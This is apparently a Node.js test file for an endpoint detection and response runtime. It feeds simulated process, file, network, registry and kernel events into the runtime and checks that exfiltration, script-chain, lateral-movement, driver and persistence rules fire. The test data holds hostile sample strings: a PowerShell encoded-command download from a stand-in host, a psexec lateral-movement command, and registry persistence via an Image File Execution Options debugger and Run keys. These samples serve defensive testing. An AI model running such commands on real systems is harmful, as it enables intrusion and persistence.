const { strict: assert } = require('assert')
const { existsSync, mkdtempSync, rmSync, writeFileSync } = require('fs')
const { tmpdir } = require('os')
const { join, resolve } = require('path')
const { spawnSync } = require('child_process')
const { createCompiledModuleResolver } = require('./lib/compiled-module-path')

const root = resolve(__dirname, '..')
const electronRoot = join(root, 'src', 'electron')
const outputRoot = join(electronRoot, '.edr-runtime-test-build')
const compiler = join(electronRoot, 'node_modules', 'typescript', 'bin', 'tsc')
const sources = [
  'edr_types.ts',
  'edr_engine.ts',
  'edr_store.ts',
  'edr_event_store.ts',
  'edr_incident_store.ts',
  'edr_runtime.ts',
].map((name) => join(electronRoot, 'main', 'modules', name))
const compiledModule = createCompiledModuleResolver(outputRoot, electronRoot)

function compileRuntime() {
  rmSync(outputRoot, { recursive: true, force: true })
  const result = spawnSync(process.execPath, [
    compiler,
    '--target', 'ES2022',
    '--module', 'commonjs',
    '--moduleResolution', 'node',
    '--strict',
    '--skipLibCheck',
    '--rootDir', electronRoot,
    '--outDir', outputRoot,
    ...sources,
  ], { cwd: electronRoot, encoding: 'utf8' })
  if (result.status !== 0) throw new Error(`EDR runtime compilation failed:\n${result.stdout}${result.stderr}`)
}

async function main() {
  const storageRoot = mkdtempSync(join(tmpdir(), 'personalsafer-edr-'))
  try {
    assert(existsSync(sources[2]), 'edr_store.ts is missing')
    assert(existsSync(sources[3]), 'edr_runtime.ts is missing')
    compileRuntime()
    const { EdrStore } = require(compiledModule('main/modules/edr_store.ts'))
    const { EdrEventStore } = require(compiledModule('main/modules/edr_event_store.ts'))
    const { EdrIncidentStore } = require(compiledModule('main/modules/edr_incident_store.ts'))
    const { EdrRuntime } = require(compiledModule('main/modules/edr_runtime.ts'))
    const { createDefaultEdrPolicy } = require(compiledModule('main/modules/edr_engine.ts'))

    let snapshots = [{
      pid: 900,
      parentPid: 1,
      createTimeMs: 9_000,
      imagePath: 'C:\\Users\\Alice\\AppData\\Local\\Temp\\payload.exe',
      processName: 'payload.exe',
      available: true,
      errorCode: 0,
    }]
    const store = new EdrStore(storageRoot, 3)
    const eventRoot = join(storageRoot, 'events')
    const eventStore = new EdrEventStore(eventRoot)
    const runtime = new EdrRuntime({
      store,
      eventStore,
      incidentStore: new EdrIncidentStore(join(storageRoot, 'incidents'), { now: () => 30_000 }),
      storageRoot,
      processProvider: () => snapshots,
      identityResolver: (pid, name, createTimeMs) => {
        assert.equal(createTimeMs, 9_000)
        return { signatureTrusted: false, publisher: '', sha256: 'a'.repeat(64) }
      },
      evaluateInitialSnapshot: true,
    })
    const processFindings = runtime.pollProcesses(10_000)
    assert(processFindings.some((item) => item.ruleId === 'EDR-PROC-001'), 'new process was not evaluated')
    assert.equal(runtime.pollProcesses(10_100).length, 0, 'unchanged snapshot was evaluated twice')

    runtime.ingestFileEvent({
      type: 'content_scan', processId: 900, processName: 'payload.exe',
      fileName: 'C:\\Users\\Alice\\secret.docx', action: 'blocked', direction: 'outbound', timestampMs: 11_000,
      details: { classification: 'Restricted' },
    })
    runtime.ingestFileEvent({ type: 'file_read', processId: 900, processName: 'payload.exe',
      fileName: 'C:\\Users\\Alice\\secret.docx', timestampMs: 11_010, details: { classification: 'Restricted' } })
    runtime.ingestFileEvent({ type: 'file_read', processId: 900, processName: 'payload.exe',
      fileName: 'C:\\Users\\Alice\\finance.xlsx', timestampMs: 11_020, details: { matches: ['secret'] } })
    runtime.ingestFileEvent({ type: 'file_write', processId: 900, processName: 'payload.exe',
      fileName: 'C:\\Users\\Alice\\bundle.zip', timestampMs: 11_030 })
    const networkFindings = runtime.ingestNetEvent({
      type: 'network_connect', processId: 900, processName: 'payload.exe',
      remoteAddress: '203.0.113.8', remotePort: 443, timestampMs: 11_100,
    })
    assert(networkFindings.some((item) => item.ruleId === 'EDR-EXFIL-001'), 'file/network correlation was not detected')
    assert(runtime.getIncidents().some((item) => item.findingIds.includes(networkFindings[0].id)), 'finding was not aggregated into an incident')
    runtime.checkpoint()
    await eventStore.flush()
    const replayedEvents = new EdrEventStore(eventRoot).replay()
    assert(replayedEvents.some((item) => item.observation.type === 'content_scan'), 'observations did not survive runtime restart')
    assert(runtime.getStatus().capabilities.some((item) => item.id === 'event_store' && item.state === 'active'), 'event store health was not exposed')

    const reloaded = new EdrRuntime({
      store: new EdrStore(storageRoot, 3), storageRoot, processProvider: () => [],
      incidentStore: new EdrIncidentStore(join(storageRoot, 'incidents'), { now: () => 30_000 }),
    })
    assert(reloaded.getFindings().some((item) => item.ruleId === 'EDR-EXFIL-001'), 'journal findings did not survive restart')
    assert(reloaded.getIncidents().some((item) => item.findingIds.includes(networkFindings[0].id)), 'incidents did not survive restart')
    assert.equal(reloaded.resolveProcessKey(900, 12_000), '900:9000', 'process checkpoint did not survive restart')

    const findingCorruptRoot = join(storageRoot, 'finding-corruption')
    const redundantFindings = new EdrStore(findingCorruptRoot, 3)
    redundantFindings.appendFindings(networkFindings)
    writeFileSync(join(findingCorruptRoot, 'findings.json'), '{broken', 'utf8')
    const recoveredFindings = new EdrStore(findingCorruptRoot, 3)
    assert.equal(recoveredFindings.loadFindings().length, networkFindings.length, 'finding backup did not recover corrupt primary')
    writeFileSync(join(findingCorruptRoot, 'findings.backup.json'), '{broken', 'utf8')
    assert.throws(() => new EdrStore(findingCorruptRoot, 3), /EDR_FINDING_STORE_CORRUPT/)

    const policy = createDefaultEdrPolicy()
    policy.policyGeneration = 2
    runtime.setPolicy(policy)
    assert.equal(runtime.getPolicy().policyGeneration, 2)
    assert.throws(() => runtime.setPolicy(createDefaultEdrPolicy()), /ROLLBACK/)
    assert.equal(new EdrStore(storageRoot, 3).loadPolicy().policyGeneration, 2, 'policy was not atomically persisted')
    writeFileSync(join(storageRoot, 'policy.json'), '{broken', 'utf8')
    assert.equal(new EdrStore(storageRoot, 3).loadPolicy().policyGeneration, 2, 'valid backup did not recover corrupt primary policy')
    writeFileSync(join(storageRoot, 'policy.json'), JSON.stringify({ schemaVersion: 1, policyGeneration: 99, rules: [] }), 'utf8')
    assert.equal(new EdrStore(storageRoot, 3).loadPolicy().policyGeneration, 2, 'semantically invalid higher-generation policy displaced valid backup')
    writeFileSync(join(storageRoot, 'policy.backup.json'), '{broken', 'utf8')
    assert.throws(() => new EdrStore(storageRoot, 3).loadPolicy(), /EDR_POLICY_CORRUPT/)

    const incompatiblePolicyRoot = join(storageRoot, 'incompatible-policy-runtime')
    const incompatibleStore = new EdrStore(incompatiblePolicyRoot, 3)
    writeFileSync(join(incompatiblePolicyRoot, 'policy.json'), '{broken', 'utf8')
    writeFileSync(join(incompatiblePolicyRoot, 'policy.backup.json'), '{broken', 'utf8')
    const fallbackRuntime = new EdrRuntime({
      store: incompatibleStore,
      storageRoot: incompatiblePolicyRoot,
      processProvider: () => [],
    })
    assert.equal(fallbackRuntime.getPolicy().policyGeneration, 1,
      'runtime did not retain built-in P0 protection after rejecting persisted policy')
    const fallbackPolicyStore = fallbackRuntime.getStatus().capabilities.find((item) => item.id === 'policy_store')
    assert.equal(fallbackPolicyStore?.state, 'degraded', 'invalid persisted policy was not surfaced as degraded')
    assert.match(fallbackPolicyStore?.details || '', /EDR_POLICY_CORRUPT/,
      'policy fallback health omitted the persisted-policy rejection reason')

    runtime.clearFindings()
    assert.equal(runtime.getFindings().length, 0)
    assert.equal(new EdrStore(storageRoot, 3).loadFindings().length, 0)

    const baselineStore = new EdrStore(join(storageRoot, 'baseline'), 3)
    const baselineRuntime = new EdrRuntime({
      store: baselineStore,
      storageRoot: join(storageRoot, 'baseline'),
      processProvider: () => snapshots,
      identityResolver: () => ({ signatureTrusted: false }),
    })
    assert.equal(baselineRuntime.pollProcesses(20_000).length, 0, 'initial process inventory generated startup findings')
    snapshots = [...snapshots, {
      pid: 901, parentPid: 1, createTimeMs: 20_100,
      imagePath: 'C:\\Users\\Alice\\Downloads\\new.exe', processName: 'new.exe',
      available: true, errorCode: 0,
    }]
    assert(baselineRuntime.pollProcesses(20_100).some((item) => item.ruleId === 'EDR-PROC-001'), 'post-baseline process start was missed')

    const failingStore = {
      loadPolicy: () => undefined,
      loadFindings: () => [],
      appendFindings: () => { throw new Error('disk full') },
      savePolicy: () => {},
      clearFindings: () => {},
    }
    const resilientRuntime = new EdrRuntime({
      store: failingStore,
      storageRoot: join(storageRoot, 'resilient'),
      processProvider: () => snapshots,
      identityResolver: () => ({ signatureTrusted: false }),
      evaluateInitialSnapshot: true,
    })
    const retained = resilientRuntime.pollProcesses(30_000)
    assert(retained.length > 0, 'persistence failure discarded in-memory findings')
    assert(resilientRuntime.getStatus().capabilities.some((item) => item.id === 'finding_store' && item.state === 'degraded'), 'persistence failure was not surfaced')

    const conflicting = runtime.getPolicy()
    conflicting.rules[0].enabled = !conflicting.rules[0].enabled
    assert.throws(() => runtime.setPolicy(conflicting), /GENERATION_CONFLICT/)

    const fileTimeEpoch = 116444736000000000n
    const transportEvent = (type, pid, createTimeMs, sequence, records) => ({
      type,
      priority: 1,
      outcome: 0,
      flags: 0,
      sequence: String(sequence),
      monotonicTime100ns: String(sequence * 100n),
      wallClockTime100ns: String(fileTimeEpoch + BigInt(createTimeMs) * 10000n),
      processCreateTime100ns: String(fileTimeEpoch + BigInt(createTimeMs) * 10000n),
      processId: pid,
      parentProcessId: 1,
      policyGeneration: 1,
      bootIdHash: '9',
      records,
      unknownRecordCount: 0,
    })
    const actorRecord = (pid, createTimeMs) => ({
      type: 1,
      flags: 0,
      kind: 'actor',
      processId: pid,
      parentProcessId: 1,
      processCreateTime100ns: String(fileTimeEpoch + BigInt(createTimeMs) * 10000n),
      parentCreateTime100ns: '0',
    })
    const kernelEventStore = new EdrEventStore(join(storageRoot, 'kernel-processes', 'events'))
    const kernelRuntime = new EdrRuntime({
      store: new EdrStore(join(storageRoot, 'kernel-processes'), 3),
      storageRoot: join(storageRoot, 'kernel-processes'),
      eventStore: kernelEventStore,
      processProvider: () => [],
      identityResolver: () => ({ signatureTrusted: false }),
      fileIdentityResolver: (path) => ({ available: true, path, signatureTrusted: false,
        catalogTrusted: false, sha256: 'd'.repeat(64) }),
    })
    const driverInventoryPolicy = kernelRuntime.getPolicy()
    driverInventoryPolicy.policyGeneration++
    driverInventoryPolicy.vulnerableDriverSha256 = ['d'.repeat(64)]
    kernelRuntime.setPolicy(driverInventoryPolicy)
    const firstKernelStart = kernelRuntime.ingestTransportEvent(transportEvent(1, 777, 40_000, 1n, [
      actorRecord(777, 40_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Users\\Alice\\Downloads\\first.exe' },
    ]))
    assert(firstKernelStart.some((item) => item.processKey === '777:40000'), 'kernel process start was not authoritative')
    kernelRuntime.pollProcesses(45_000)
    assert(kernelRuntime.getStatus().capabilities.some((item) =>
      item.id === 'process_snapshot' && item.state === 'active'), 'polling correction downgraded the authoritative kernel process sensor')
    kernelRuntime.ingestTransportEvent(transportEvent(2, 777, 40_000, 2n, [actorRecord(777, 40_000)]))
    const reusedKernelStart = kernelRuntime.ingestTransportEvent(transportEvent(1, 777, 50_000, 3n, [
      actorRecord(777, 50_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Users\\Alice\\Downloads\\second.exe' },
    ]))
    assert(reusedKernelStart.some((item) => item.processKey === '777:50000'), 'PID reuse was not represented as a new process instance')
    assert(!reusedKernelStart.some((item) => item.processKey === '777:40000'), 'PID reuse was correlated to the exited process instance')
    const scriptStart = kernelRuntime.ingestTransportEvent(transportEvent(1, 778, 60_000, 4n, [
      actorRecord(778, 60_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' },
      { type: 3, flags: 0, kind: 'command_line', value: 'powershell.exe -EncodedCommand SECRETBASE64; iwr https://secret.example.test/payload' },
    ]))
    assert(!scriptStart.some((item) => item.ruleId === 'EDR-PROC-003'), 'kernel command line fired without a correlated effect')
    const scriptEffect = kernelRuntime.ingestTransportEvent(transportEvent(7, 778, 60_000, 5n, [
      actorRecord(778, 60_000),
      { type: 8, flags: 0, kind: 'network_endpoint', remoteAddress: '203.0.113.30', remotePort: 443, direction: 2 },
    ]))
    assert(scriptEffect.some((item) => item.ruleId === 'EDR-PROC-003'), 'kernel command-line record did not feed the script-chain rule')
    assert(kernelRuntime.getStatus().capabilities.some((item) => item.id === 'command_line_sensor' && item.state === 'active'),
      'validated command-line sensor was not marked active')
    kernelRuntime.ingestTransportEvent(transportEvent(1, 780, 62_000, 51n, [
      actorRecord(780, 62_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Windows\\System32\\cmd.exe' },
      { type: 3, flags: 0, kind: 'command_line', value: 'cmd.exe /c psexec \\\\10.0.0.8 whoami' },
    ]))
    const lateralFromTransport = kernelRuntime.ingestTransportEvent(transportEvent(7, 780, 62_000, 52n, [
      actorRecord(780, 62_000),
      { type: 8, flags: 0, kind: 'network_endpoint', remoteAddress: '10.0.0.8', remotePort: 445, direction: 2 },
    ]))
    assert(lateralFromTransport.some((item) => item.ruleId === 'EDR-LATERAL-001'),
      'bounded kernel command line did not produce command tokens for the P1 sequence rules')
    const blockedDriver = transportEvent(3, 778, 60_000, 6n, [
      actorRecord(778, 60_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Users\\Alice\\Downloads\\vulnerable.sys' },
      { type: 8, flags: 0, kind: 'image_load', imageBase: '0', imageSize: '0',
        systemModeImage: true, signatureLevel: 0, signatureType: 0 },
    ])
    blockedDriver.outcome = 2
    const driverFindings = kernelRuntime.ingestTransportEvent(blockedDriver)
    assert(driverFindings.some((item) => item.ruleId === 'EDR-DRV-001' &&
      item.evidence.vulnerableHash === true && item.evidence.sha256 === 'd'.repeat(64)),
    'driver transport event was not enriched with local file identity')
    const registryEvent = transportEvent(5, 778, 60_000, 6n, [
      actorRecord(778, 60_000),
      { type: 4, flags: 0, kind: 'target_path', value: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe' },
      { type: 5, flags: 0, kind: 'registry', operation: 2, targetFamily: 2, valueType: 1, valueSize: 64, valueDigest: '1' },
      { type: 11, flags: 0, kind: 'registry_value_name', value: 'Debugger' },
      { type: 13, flags: 0, kind: 'registry_string_data', value: 'C:\\Users\\Alice\\AppData\\Local\\Temp\\debugger.exe -x' },
    ])
    registryEvent.outcome = 2
    const registryFindings = kernelRuntime.ingestTransportEvent(registryEvent)
    assert(registryFindings.some((item) => item.ruleId === 'EDR-PERSIST-002' && item.mode === 'block'),
      'bounded registry payload did not feed the persistence rule')
    kernelRuntime.ingestFileEvent({
      type: 'registry_change', processId: 778, processKey: '778:60000', processName: 'powershell.exe',
      target: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\EvilSvc', timestampMs: 61_000,
      details: { valueName: 'ImagePath' },
    })
    assert.equal(kernelRuntime.resolvePersistenceActor('service:EvilSvc', 'service', 61_500), '778:60000',
      'recent registry actor was not associated with the signed service baseline drift')
    assert.equal(kernelRuntime.resolvePersistenceActor('service:EvilSvc', 'service', 200_000), null,
      'stale registry actor was associated with persistence drift')
    assert.equal(kernelRuntime.resolvePersistenceActor('service:OtherSvc', 'service', 61_500), null,
      'unrelated registry actor was associated with persistence drift')
    kernelRuntime.ingestFileEvent({
      type: 'registry_change', processId: 778, processKey: '778:60000', processName: 'powershell.exe',
      target: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', timestampMs: 61_100,
      details: { registryValueName: 'EvilRun' },
    })
    assert.equal(kernelRuntime.resolvePersistenceActor('autorun:hklm-run:EvilRun', 'autorun', 61_500), '778:60000',
      'registry value name was not associated with autorun baseline drift')
    const mismatchedActor = actorRecord(777, 50_000)
    mismatchedActor.parentProcessId = 99
    assert.equal(kernelRuntime.ingestTransportEvent(transportEvent(3, 777, 50_000, 7n, [mismatchedActor])).length, 0,
      'event with a mismatched actor parent was accepted')
    assert(kernelRuntime.getStatus().capabilities.some((item) =>
      item.id === 'event_transport' && item.state === 'degraded'), 'actor mismatch did not degrade transport health')
    assert.equal(kernelRuntime.ingestFileEvent({
      type: 'content_scan', processId: 779, processName: 'short.exe', fileName: 'C:\\Users\\Alice\\secret.docx',
      action: 'blocked', direction: 'outbound', timestampMs: 70_010,
      details: { classification: 'Restricted' },
    }).length, 0, 'orphan file event should wait for its authoritative process instance')
    kernelRuntime.ingestFileEvent({ type: 'file_read', processId: 779, processName: 'short.exe',
      fileName: 'C:\\Users\\Alice\\one.docx', timestampMs: 70_011, details: { classification: 'Restricted' } })
    kernelRuntime.ingestFileEvent({ type: 'file_read', processId: 779, processName: 'short.exe',
      fileName: 'C:\\Users\\Alice\\two.xlsx', timestampMs: 70_012, details: { matches: ['secret'] } })
    kernelRuntime.ingestFileEvent({ type: 'file_write', processId: 779, processName: 'short.exe',
      fileName: 'C:\\Users\\Alice\\bundle.zip', timestampMs: 70_013 })
    kernelRuntime.ingestTransportEvent(transportEvent(1, 779, 70_000, 8n, [
      actorRecord(779, 70_000),
      { type: 2, flags: 0, kind: 'image_path', value: 'C:\\Users\\Alice\\AppData\\Local\\Temp\\short.exe' },
    ]))
    const deferredNetwork = kernelRuntime.ingestTransportEvent(transportEvent(7, 779, 70_000, 9n, [
      actorRecord(779, 70_000),
      { type: 8, flags: 0, kind: 'network_endpoint', remoteAddress: '203.0.113.40', remotePort: 443, direction: 2 },
    ]))
    assert(deferredNetwork.some((item) => item.ruleId === 'EDR-EXFIL-001' && item.processKey === '779:70000'),
      'out-of-order file event was lost before the authoritative short-lived process start arrived')
    await kernelEventStore.flush()
    const persistedKernelEvents = new EdrEventStore(join(storageRoot, 'kernel-processes', 'events')).replay()
    const persistedText = JSON.stringify(persistedKernelEvents)
    assert(!persistedText.includes('SECRETBASE64') && !persistedText.includes('secret.example.test'),
      'raw command line was persisted in the EDR event store')
    assert(persistedText.includes('commandLineSha256'), 'redacted command-line evidence digest was not persisted')
    assert(!persistedText.includes('debugger.exe -x') && persistedText.includes('registryDataSha256'),
      'raw registry string data was persisted instead of bounded metadata')
    process.stdout.write('EDR runtime tests passed.\n')
  } finally {
    rmSync(storageRoot, { recursive: true, force: true })
    rmSync(outputRoot, { recursive: true, force: true })
  }
}

main().catch((error) => {
  console.error(error)
  process.exitCode = 1
})
